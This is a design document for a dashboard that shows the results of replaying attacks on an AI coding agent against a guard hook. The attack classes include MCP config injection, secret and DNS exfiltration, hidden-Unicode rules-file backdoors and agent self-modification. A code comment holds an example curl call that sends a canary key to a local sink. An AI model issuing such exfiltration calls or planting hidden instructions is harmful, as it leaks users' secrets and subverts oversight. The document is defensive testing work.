# Design Document

## Overview

The dashboard is a static page built with Vite from vanilla TypeScript. At load it fetches `./results.json`, validates it, and renders a summary header, a class filter, and either a card list or a timeline. All rendering uses `document.createElement` and `textContent`. There is no framework, no runtime dependency, and no request to any other origin.

Decisions:
- **No logic beyond display.** Scores, verdicts, and counts come from `results.json`. The page only computes presentation values (blocked percent, class coverage, CSS variables). The smoke script recomputes the same numbers from the file to cross-check.
- **Additive results fields.** The card needs the artifact text, vector, per-event summaries, and rule ids. These optional fields are now defined by the attack-corpus-replay spec (requirement 8.8 and 8.9) and `schemaVersion` stays 1. See Cross-spec changes.
- **Reveal, never inject.** Artifact text is split into plain runs and hidden code points. Each hidden code point becomes a chip element. No raw hidden character reaches the DOM, so an A6 artifact cannot reorder the page.
- **Effects are a function of data.** One CSS variable per card, `--possession` (0 to 1), drives glitch amplitude. Reduced motion or the toggle removes every animation, and every state is also shown in text and shape.
- **Own static server.** `npm run demo` serves `dashboard/dist` with a small `node:http` server bound to `127.0.0.1`. It needs no Vite at runtime, and the same server code is reused by the smoke script.
- **Browser check without a download.** `puppeteer-core` drives the system Chrome. Playwright would also work, but `puppeteer-core` ships no browser and has a smaller footprint. The path is configurable.

## Architecture

```mermaid
flowchart TD
  subgraph build[npm run demo]
    B1[build hook bundle] --> B2[replay corpus through real hook]
    B2 --> RJ[dashboard/public/results.json]
    RJ --> B3[vite build -> dashboard/dist]
    B3 --> SRV[bin/serve-dashboard.ts<br/>127.0.0.1 only]
    B2 --> TBL[print summary table]
    SRV --> URL[print Dashboard: http://127.0.0.1:4173/]
  end
  subgraph page[dashboard/src]
    LOAD[load.ts fetch + validate] --> STATE[state.ts<br/>view, filter, selected attack, effects]
    STATE --> HDR[header.ts summary]
    STATE --> CARDS[cards.ts cards view]
    STATE --> TL[timeline.ts timeline view]
    CARDS --> METER[meter.ts]
    CARDS --> REVEAL[reveal.ts hidden Unicode chips]
    CARDS --> STAMP[stamp.ts]
    THEME[theme.ts tokens -> CSS vars] --> HDR
    THEME --> CARDS
    THEME --> TL
  end
  URL --> page
  subgraph check[npm run dashboard:smoke]
    CH[puppeteer-core + /usr/bin/google-chrome] --> page
    CH --> SS[docs/screenshots/*.png]
  end
```

```mermaid
sequenceDiagram
  participant U as user / judge
  participant P as page (main.ts)
  participant L as load.ts
  participant V as results.schema.json
  participant R as renderers
  U->>P: open http://127.0.0.1:4173/#A6-001-...
  P->>L: fetch ./results.json
  L->>V: validate
  alt invalid or missing
    L-->>P: error list
    P->>R: render error panel (role=alert)
  else valid
    L-->>P: ResultsFile
    P->>R: header, filter, active view
    R-->>U: cards with meters, stamps, revealed artifacts
    U->>P: Tab / Enter / arrow keys (filter, tab switch, selector)
    P->>R: re-render view, update URL fragment, announce count (aria-live)
  end
```

The timeline view, for one attack:

```mermaid
flowchart LR
  A[ATTACK<br/>artifact path + vector] --> T[TOOL CALLS<br/>events, goal steps marked]
  T --> C[CANARY HIT<br/>unwarded: wouldHitSink]
  C --> W[WARD<br/>rule id + reason]
  W --> R[REPLAY<br/>BLOCKED or POSSESSED, exit codes]
```

## Components and Interfaces

### Results extension (shared type, owned by the replay spec's report module, extended here)

```ts
// src/replay/report.ts additions (all optional for old files)
export interface AttackResultExt extends AttackResult {
  vector?: Vector;
  poisonedArtifact?: { path: string; text: string; hiddenChars?: string[] };
  events: Array<AttackResult['events'][number] & {
    summary?: string;          // scrubbed, e.g. "shell: curl http://127.0.0.1:8666/?k=HEXPROOF_CANARY_..."
    wouldHitSink?: boolean;
    ruleId?: string | null;    // parsed from "HEXPROOF BLOCKED [id]"
  }>;
}
```
`summary` is built by the runner from the normalised call (`kind`, program or path, host) with a 160-character cap. The dashboard's `results.schema.json` is generated from these types.

### Dashboard modules

```ts
// dashboard/src/load.ts
export interface LoadResult { ok: true; data: ResultsFile } | { ok: false; errors: string[] }
export function loadResults(fetchFn: typeof fetch, url?: string): Promise<LoadResult>;
export function validateResults(raw: unknown): string[];            // shared generated schema

// dashboard/src/derive.ts  (pure, unit-tested)
export interface HeaderModel {
  attackCount: number; classesCovered: number; classesTotal: 7;
  blockedPercent: number; possessedCount: number; falsePositives: number;
  unwardedMean: number; wardedMean: number;
  hookShort: string; ruleSetHash: string | null; generatedAt: string;
  banner: 'ALL WARDS HOLD' | 'POSSESSION DETECTED' | 'FALSE POSITIVES DETECTED' | 'NO DATA';
}
export function headerModel(r: ResultsFile): HeaderModel;
export function cardModel(a: AttackResultExt): CardModel;           // handles invalid data -> { invalid: true }
export function timelineModel(a: AttackResultExt): TimelineStage[];
export function possessionVar(score: number): number;               // clamp(score / 100, 0, 1)

// dashboard/src/reveal.ts  (pure)
export type HiddenFamily = 'bidi' | 'tag' | 'zero-width' | 'control';
export type Segment = { kind: 'text'; text: string } | { kind: 'hidden'; codePoint: number; family: HiddenFamily; label: string };
export function revealSegments(text: string): Segment[];             // never throws; lone surrogates become label 'U+D800 LONE SURROGATE'
export function countByFamily(segs: Segment[]): Record<HiddenFamily, number>;
export function codePointLabel(cp: number): string;                  // 'U+202E RLO', 'U+E0041 TAG A', ...

// dashboard/src/dom.ts  (the only DOM construction helpers; no innerHTML anywhere)
export function el<K extends keyof HTMLElementTagNameMap>(tag: K, props?: Props, ...children: Array<Node | string>): HTMLElementTagNameMap[K];

// dashboard/src/meter.ts, stamp.ts, cards.ts, timeline.ts, header.ts, filter.ts, tabs.ts
export function renderMeter(opts: { label: string; value: number; kind: 'unwarded' | 'warded'; sink: boolean | null }): HTMLElement;
export function renderStamp(a: CardModel): HTMLElement;
export function renderCards(models: CardModel[], ctx: ViewCtx): HTMLElement;
export function renderTimeline(a: CardModel | null, ctx: ViewCtx): HTMLElement;

// dashboard/src/state.ts
export interface UiState { view: 'cards' | 'timeline'; classFilter: AttackClass | 'all'; selected: string | null; effects: boolean }
export function parseHash(hash: string): Partial<UiState>;
export function formatHash(s: UiState): string;                       // "#view=timeline&class=A6&attack=A6-001-..."
export function initialEffects(matchMedia: (q: string) => { matches: boolean }): boolean; // false when reduced motion

// dashboard/src/theme.ts
export const tokens: Record<string, string>;                          // hex colors and sizes
export const contrastPairs: Array<{ fg: string; bg: string; min: number; use: string }>;
export function applyTokens(root: HTMLElement): void;                 // sets CSS custom properties
```

Fragment grammar: `#attack=<id>` selects and scrolls to a card, `#view=timeline&attack=<id>` opens the timeline, `&class=A4` filters. A bare `#<attack id>` is also accepted (requirement 3.7).

### Hidden code point table (reveal.ts)

| Family | Code points | Example labels |
| --- | --- | --- |
| bidi | U+202A to U+202E, U+2066 to U+2069, U+200E, U+200F, U+061C | `U+202E RLO`, `U+2066 LRI` |
| tag | U+E0000 to U+E007F | `U+E0041 TAG A`, `U+E007F CANCEL TAG` |
| zero-width | U+200B, U+200C, U+200D, U+2060, U+FEFF after position 0, U+00AD | `U+200B ZWSP`, `U+200D ZWJ` |
| control | C0 and C1 controls except `\t` and `\n`, and U+2028, U+2029 | `U+0007 BEL` |

This table is a copy of the sets in `src/normalize` (`foldText`) plus a few display-only extras (U+200E, U+200F, U+061C, U+00AD, controls). A parity test asserts that the dashboard set is a superset of the normaliser's hidden set, so a character the ward blocks is always shown. The dashboard does not import from `src/` (it reads `results.json` only).

### Theme tokens and contrast

Colors are defined once in `theme.ts` and mirrored as CSS custom properties. Computed contrast ratios against the card panel `#171322` (page background `#0c0a12`):

| Token | Hex | Use | Ratio |
| --- | --- | --- | --- |
| `--text` | `#ece8f5` | body text on page background | 16.3 (on `#0c0a12`), 15.1 (on panel) |
| `--muted` | `#b4acc8` | secondary text | 8.4 |
| `--blocked` | `#6ef0a8` | BLOCKED stamp, ward lane | 12.8 |
| `--possessed` | `#ff6b8a` | POSSESSED stamp, meter fill | 6.7 |
| `--warn` | `#ffc857` | warnings, false-positive alert | 11.8 |
| `--accent` | `#b79cff` | headings, active tab | 8.0 |
| `--link` | `#8ecbff` | links | 10.5 |
| `--chip-bidi` | `#ff9e64` | bidi chip text | 9.0 |
| `--chip-tag` | `#7dd3fc` | tag chip text | 10.9 |
| `--chip-zw` | `#f0abfc` | zero-width chip text | 10.4 |
| `--focus` | `#ffe066` | focus ring (3 px) | 15.1 (page), 14.0 (panel) |
| `--border` | `#6b5f8f` | meter track outline, control borders (non-text, needs 3:1) | 3.2 |
| button text | `#0c0a12` on `#b79cff` | filled buttons | 8.6 |

Ratios were computed with the WCAG relative-luminance formula while writing this spec. `contrastPairs` lists every pair with its minimum (4.5, or 3 for non-text and large text), and a unit test recomputes them, so a later token change that breaks AA fails the build. Chips carry their family name as text, so the three chip colors are never the only signal.

### Effects

| Effect | Trigger | Implementation |
| --- | --- | --- |
| Title glitch | `--possession` greater than 0 | CSS `clip-path` jitter and a text-shadow offset, amplitude `calc(var(--possession) * 3px)`, 2 Hz max |
| Meter flicker | unwarded fill when score is above 50 | opacity step animation, 2 Hz max, ends after 3 cycles |
| Possessed pulse | verdict `POSSESSED` | outline pulse at 1 Hz, persists |
| Seal stamp | verdict `BLOCKED` | one-time scale and rotation settle, then static |
| Canary flash | `sinkReachedUnwarded` | one 400 ms highlight on the "canary reached" marker |

Under `prefers-reduced-motion: reduce`, or with the toggle off, a root class `no-fx` removes all `animation`, `transition`, and `clip-path` jitter, and the static styles (fill length, text, borders) carry the same meaning. A `matchMedia` listener updates the state when the preference changes.

### Static server and demo

```ts
// src/serve/static.ts  (shared by demo and smoke)
export interface ServeOptions { root: string; port: number; host?: '127.0.0.1' }
export function startStaticServer(o: ServeOptions): Promise<{ url: string; port: number; close(): Promise<void> }>;
export function resolveSafe(root: string, urlPath: string): string | null;   // rejects traversal, encoded dots, NUL, symlink escape
export function pickPort(start: number, end: number, isFree: (p: number) => Promise<boolean>): Promise<number | null>;

// bin/demo.ts   steps: build hook, replay, build dashboard, print table, serve, print URL
// scripts/dashboard-smoke.mjs   puppeteer-core, system Chrome
```

Server behaviour: `GET` and `HEAD` only, MIME map for the few file types the build emits, `Cache-Control: no-store`, `X-Content-Type-Options: nosniff`, `Content-Security-Policy` header identical to the page's meta tag, 404 for everything else, and the listener binds to the literal host `127.0.0.1`. This is a local listener, not an outbound call, and does not conflict with the "no outbound network" rule. Port 8666 is never used (that is the canary sink).

`npm run demo` runs the steps in order and keeps going to serve even after a replay failure, so the failing card is visible. The exit code reflects the replay result.

### Smoke script flow

1. Resolve Chrome (`HEXPROOF_CHROME` or `/usr/bin/google-chrome`); exit 2 if absent.
2. Start the static server on port 0.
3. Launch headless Chrome with `--no-sandbox` only when `HEXPROOF_CHROME_NO_SANDBOX=1` (off by default), a temporary user data directory, and request interception that aborts and records any non-loopback request.
4. Load `/`, wait for `[data-ready="true"]`, collect console and page errors.
5. Run assertions (requirement 13.3, 10.8), keyboard checks (13.5), the reduced-motion check (13.6).
6. Take the five screenshots, then close the browser and server.
7. Print a one-line summary and exit 0 only if every check passed.

## Data Models

- `ResultsFile` and `AttackResult` from the replay spec, plus the additive fields above.
- `CardModel`: `{ id, title, cls, className, vector, source: { href, label }, artifact: { path, segments, counts, truncated } | null, unwarded: number, warded: number, sinkUnwarded: boolean, sinkWarded: boolean, verdict, events: EventRow[], invalid?: string }`.
- `TimelineStage`: `{ key: 'attack' | 'calls' | 'canary' | 'ward' | 'replay'; title: string; unwarded: string[]; warded: string[]; empty: boolean }`.
- `UiState` and fragment grammar above.
- Class names: A1 settings tampering, A2 MCP config injection, A3 remote schema exfiltration, A4 secret egress, A5 DNS exfiltration, A6 rules-file backdoor, A7 agent self-modification.
- Screenshots: `docs/screenshots/01-overview.png`, `02-card-a6-hidden-unicode.png`, `03-timeline.png`, `04-mobile.png`, `05-reduced-motion.png`.

## Error Handling

| Condition | Page behaviour |
| --- | --- |
| `results.json` missing or HTTP error | error panel (`role="alert"`): "Run npm run demo to generate results.json" |
| Invalid JSON | same panel with "results.json is not valid JSON" |
| Schema validation fails | panel listing each failing field path, nothing else rendered |
| `attacks` empty | header with zeros, "no attacks recorded" |
| Unknown class, malformed events, or out-of-range score on one attack | that card shows "invalid data" with the id and reason, others render |
| Missing `poisonedArtifact` | "no artifact recorded" |
| `publicSource` not an `https` URL | shown as plain text, not a link |
| Lone surrogates or huge artifact text | `revealSegments` never throws, excerpt capped at 2000 characters before reveal |
| Any value that would print `NaN`, `undefined`, or `null` | replaced by an em dash placeholder with an accessible name `not available` |
| `matchMedia` unavailable | effects default off |

Smoke and demo failure codes: smoke 0 pass, 1 check failed, 2 Chrome missing; demo 0 all blocked, 1 replay failure, 3 bundle missing, 4 corpus invalid (reuses replay codes).

## Correctness Properties

1. **Display equals data.** For any valid `ResultsFile`, the header model, card models, and rendered text equal the values in the file: counts, scores, verdicts, rule ids, and stderr lines. Validates: Requirements 2.1, 2.2, 3.2, 3.5, 5.3, 6.3, 6.4.
2. **Blocked percent.** `headerModel` returns `100 * blockedCount / attackCount` rounded to one decimal, and 0 for zero attacks. Validates: Requirements 2.1, 14.3.
3. **Banner logic.** The banner is `FALSE POSITIVES DETECTED` when false positives exist, `POSSESSION DETECTED` when any attack is possessed, `ALL WARDS HOLD` only when neither applies and at least one attack exists. Validates: Requirements 2.4, 2.5, 2.6.
4. **Reveal is total and visible.** For any string, `revealSegments` returns segments without throwing, the concatenation of text segments contains no hidden code point, and every hidden code point in the input appears as exactly one hidden segment. Validates: Requirements 4.2, 4.3, 4.8.
5. **Reveal covers the ward set.** Every code point that the ward engine treats as hidden is in the dashboard's hidden set. Validates: Requirements 4.2, 4.3.
6. **Meter fidelity.** For any score in [0, 100], the rendered meter has `aria-valuenow` equal to the score, fill width equal to the score percent, and visible text equal to the score. Out-of-range or non-numeric input renders as invalid. Validates: Requirements 5.2, 5.3, 5.6.
7. **Stamp matches verdict.** BLOCKED verdict renders only a BLOCKED stamp, POSSESSED only a POSSESSED stamp, never both. Validates: Requirements 6.1, 6.2.
8. **Effects follow data and preference.** `possessionVar(score)` is in [0, 1] and monotonic. With reduced motion or the toggle off, no element has an animation or transition, and text content is identical with effects on and off. Validates: Requirements 9.2, 9.5, 9.6, 9.7.
9. **Contrast floor.** Every pair in `contrastPairs` meets its minimum ratio. Validates: Requirements 10.1, 10.2.
10. **No unsafe DOM sinks.** No file in `dashboard/src/` uses `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, or `new Function`. Validates: Requirements 11.3, 11.4, 1.6.
11. **Offline.** The built page and the smoke run make no request to a non-loopback host, and `dist/index.html` has the required CSP meta tag. Validates: Requirements 11.1, 11.2, 9.1.
12. **Server confinement.** `resolveSafe` returns null for any path that leaves the root (traversal, encoded dots, absolute, NUL, symlink escape), and the server binds only to `127.0.0.1`. Validates: Requirements 11.5.
13. **Fragment round trip.** For any `UiState`, `parseHash(formatHash(s))` equals `s`. A bare attack-id fragment selects that card. Validates: Requirements 3.7, 7.4, 8.3.
14. **Robust rendering.** For any generated `ResultsFile` with some malformed attacks, the page renders valid cards and flags invalid ones, and never displays `NaN`, `undefined`, or `null`. Validates: Requirements 14.3, 14.4, 14.5.
15. **Keyboard operability.** In the browser, the skip link is first in tab order, filters toggle with Enter, and tabs switch with arrow keys. Validates: Requirements 7.1, 8.1, 8.4, 8.5, 13.5.
16. **Demo contract.** `npm run demo` prints the summary table and `Dashboard: http://127.0.0.1:<port>/`, needs no env vars, and serves a page whose smoke checks pass. Validates: Requirements 12.1, 12.2, 12.3, 12.4, 13.3.

## Testing Strategy

- **Unit (vitest):** `derive.ts`, `reveal.ts`, `state.ts`, `theme.ts` contrast, `resolveSafe`, `pickPort`, and schema validation are pure and tested directly. DOM builders are tested with a minimal DOM (jsdom as a dev dependency) for meter attributes, stamp text, chip rendering, and the no-`innerHTML` guarantee.
- **Source scan test:** a vitest file greps `dashboard/src/` for the banned DOM sinks and for `http://` or `https://` string literals other than documented source-link handling.
- **Property (fast-check):** reveal totality over arbitrary strings with hidden code points and lone surrogates, fragment round trip, robust rendering over mutated results files, meter fidelity over numbers.
- **Fixtures:** a hand-written `results.fixture.json` with one attack per class (including an A6 entry with bidi, tag, and zero-width characters, and a deliberately POSSESSED entry) used by unit and smoke tests. The real `results.json` is also checked in the smoke run.
- **Smoke (not in `npm test`):** `npm run dashboard:smoke` with the system Chrome; saves the five screenshots; fails on console errors, external requests, or any assertion in requirement 13.3.
- **Manual review:** screenshots reviewed once per change to the theme. WCAG contrast is automated, and a keyboard-only pass is part of the smoke script.
- **No network, no Kiro, no AWS** in any test.

## Cross-spec changes

- `attack-corpus-replay`: the optional per-attack and per-event fields listed above are merged into that spec (requirements 8.8 and 8.9, design `AttackResult`, task 8). Dashboard task 1 verifies them and regenerates `results.schema.json`. The `npm run demo` definition is also merged there (requirement 9.1); this spec owns the dashboard build and serve steps, `--no-serve`, and `--port`.
- `package.json`: adds devDependencies `vite`, `puppeteer-core`, `jsdom`, and scripts `dashboard:build`, `dashboard:smoke`.
- `structure.md`: adds `docs/screenshots/`, `src/serve/`, and `scripts/`.
